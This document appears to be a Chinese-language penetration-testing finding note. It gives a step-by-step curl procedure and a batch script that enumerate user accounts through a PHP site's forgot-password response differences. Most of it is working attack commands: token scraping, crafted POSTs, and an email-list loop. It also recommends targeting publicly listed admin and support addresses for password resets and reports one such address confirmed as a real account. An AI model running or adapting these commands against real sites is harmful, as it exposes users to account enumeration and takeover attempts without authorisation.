# 自研 PHP 站 找回密码接口 响应差异 ⇒ 账号存在性枚举

## 前置条件
- 无需认证/无需账号。
- 入口形如 `GET /?a=forgot_password`，表单内带 `form_id` 与 `form_token`。
- `form_token` 为**一次性**且与 `form_id` 配对：缺失 / 复用已消费 token / 空串 / 伪造 / form_id 不匹配时，
  服务端一律 200 静默重渲染原表单，**不返回任何提示文案**（不是报错，也不是"未找到账号"）。
  → 所以"提交后什么提示都没有"不能当作不可枚举的结论，必须先用已知存在/不存在样本校准。
- 直连测试。执行机若配了本地代理，对该类站点可能直接 TLS EOF，务必 `curl --noproxy '*'`。

## 请求与判据

### 1) 取一次性令牌
```bash
T=<target-domain>
curl -sS --noproxy '*' -c cj.txt "https://$T/?a=forgot_password" -o page.html
# 从表单中提取 form_id / form_token（字段名以页面实际为准）
grep -oE 'name="form_id"[^>]*value="[^"]+"' page.html
grep -oE 'name="form_token"[^>]*value="[^"]+"' page.html
```

### 2) 信号 A：不存在的邮箱
```bash
curl -sS --noproxy '*' -b cj.txt -c cj.txt -o a.html -w '%{http_code} %{size_download}\n' \
  -X POST "https://$T/?a=forgot_password" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'a=forgot_password' \
  --data-urlencode 'action=forgot_password' \
  --data-urlencode 'email=nobody_<ts>@example.invalid' \
  --data-urlencode 'form_id=<FORM_ID>' \
  --data-urlencode 'form_token=<FORM_TOKEN>'
grep -o 'No accounts found for provided info.' a.html
```
预期：`200`，响应体约 14.5KB，正文出现 `No accounts found for provided info.`

### 3) 信号 B：存在的邮箱（换新会话、重新取 token 和 form_id）
```bash
curl -sS --noproxy '*' "https://$T/?a=forgot_password" -o page2.html   # 取 fresh id/token
curl -sS --noproxy '*' -o b.html -w '%{http_code} %{size_download}\n' \
  -X POST "https://$T/?a=forgot_password" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'a=forgot_password' \
  --data-urlencode 'action=forgot_password' \
  --data-urlencode 'email=<known-exists@target>' \
  --data-urlencode 'form_id=<FRESH_FORM_ID>' \
  --data-urlencode 'form_token=<FRESH_FORM_TOKEN>'
grep -o 'Your accound was found[^<]*' b.html
```
预期：`200`，响应体约 13.2KB，正文出现
`Your accound was found. Please check your e-mail address and follow confirm URL to reset your password.`
且原 `forgotform` 表单段落整体消失。

最省事的"已知存在"样本：站点页脚/联系页公开的 support、contact、admin 邮箱。
这类邮箱在不少自建站上本身就是真实注册账号（常为管理员/客服），打中即同时拿到一个可定向重置的账号。

### 4) 阴性对照（必做，用来排除"无令牌绕过"和误判）
| 提交方式 | 预期 |
|---|---|
| 复用已消费的旧 token | 200，重渲染表单，无任何文案 |
| 不带 form_token | 同上 |
| form_token 为空 | 同上 |
| 伪造 form_token | 同上 |
| form_id 与 token 不匹配 | 同上 |

如果上述任一情况出现了信号 A/B 的文案，说明令牌校验被绕过，判据要重新校准。

## 判据总结
- 判存在：正文含 "Your accound was found"，且表单被移除，响应体偏短。
- 判不存在：正文含 "No accounts found for provided info."，响应体偏长约 0.5~1.2KB。
- 无任何文案：令牌问题 / 请求字段缺失，**该次结果作废**，重新 GET 取 token 再打。
- 长度差随版本/模板浮动（实测见过 ~1.2KB 与 ~560B 两种），**文案才是主判据，长度只做辅助**。

## 批量枚举参考骨架（未单独实测，按实际字段名调整）
```bash
while read -r em; do
  html=$(curl -sS --noproxy '*' -c cj2.txt "https://$T/?a=forgot_password")
  fid=$(printf '%s' "$html" | grep -oE 'name="form_id"[^>]*value="[^"]+"' | head -1 | sed 's/.*value="//;s/"$//')
  ftk=$(printf '%s' "$html" | grep -oE 'name="form_token"[^>]*value="[^"]+"' | head -1 | sed 's/.*value="//;s/"$//')
  [ -z "$ftk" ] && { echo "TOKEN_FAIL $em"; continue; }
  body=$(curl -sS --noproxy '*' -b cj2.txt -X POST "https://$T/?a=forgot_password" \
    --data-urlencode 'a=forgot_password' --data-urlencode 'action=forgot_password' \
    --data-urlencode "email=$em" --data-urlencode "form_id=$fid" --data-urlencode "form_token=$ftk")
  case "$body" in
    *"Your accound was found"*) echo "EXISTS $em" ;;
    *"No accounts found"*)      echo "ABSENT $em" ;;
    *)                          echo "INCONCLUSIVE $em" ;;
  esac
  sleep 2
done < emails.txt
```

## 常见失败原因
- 忘了 `--noproxy '*'`：走本地代理拿到 TLS EOF / 代理页，全判为 INCONCLUSIVE。
- 复用 token：token 一次性，第二次起全部静默重渲染，被误判成"不枚举"。
- 漏了 `action=forgot_password` 或 `a=forgot_password`：服务端不进入处理分支，同样静默重渲染。
- 只看 HTTP 状态码：两条分支都是 200，必须比文案/长度。
- 目标改版后文案变化：先跑「不存在 + 已知存在」两个校准样本再批量。

## 复验补充（task#197 / finding#128）
- 站点页脚公开的联系邮箱（形如 `Support@<target>`）经实测**就是真实注册账号**：提交后返回信号 B，
  可直接作为定向密码重置/登录目标，不用先去猜邮箱。
- 复验响应长度：存在 13951B / 不存在 14511B（同一版本内差约 560B），与首次实测的 ~1.2KB 不同；
  再次说明长度差不能当阈值，必须按文案判定。
- 该站平台代理（127.0.0.1:8788）会在约 12s 掐断连接（HTTP 000），必须 `--noproxy '*'` 直连；
  IPv6-only 环境下用 `curl --resolve <host>:443:<IPv6>` 或 `-6` 固定地址。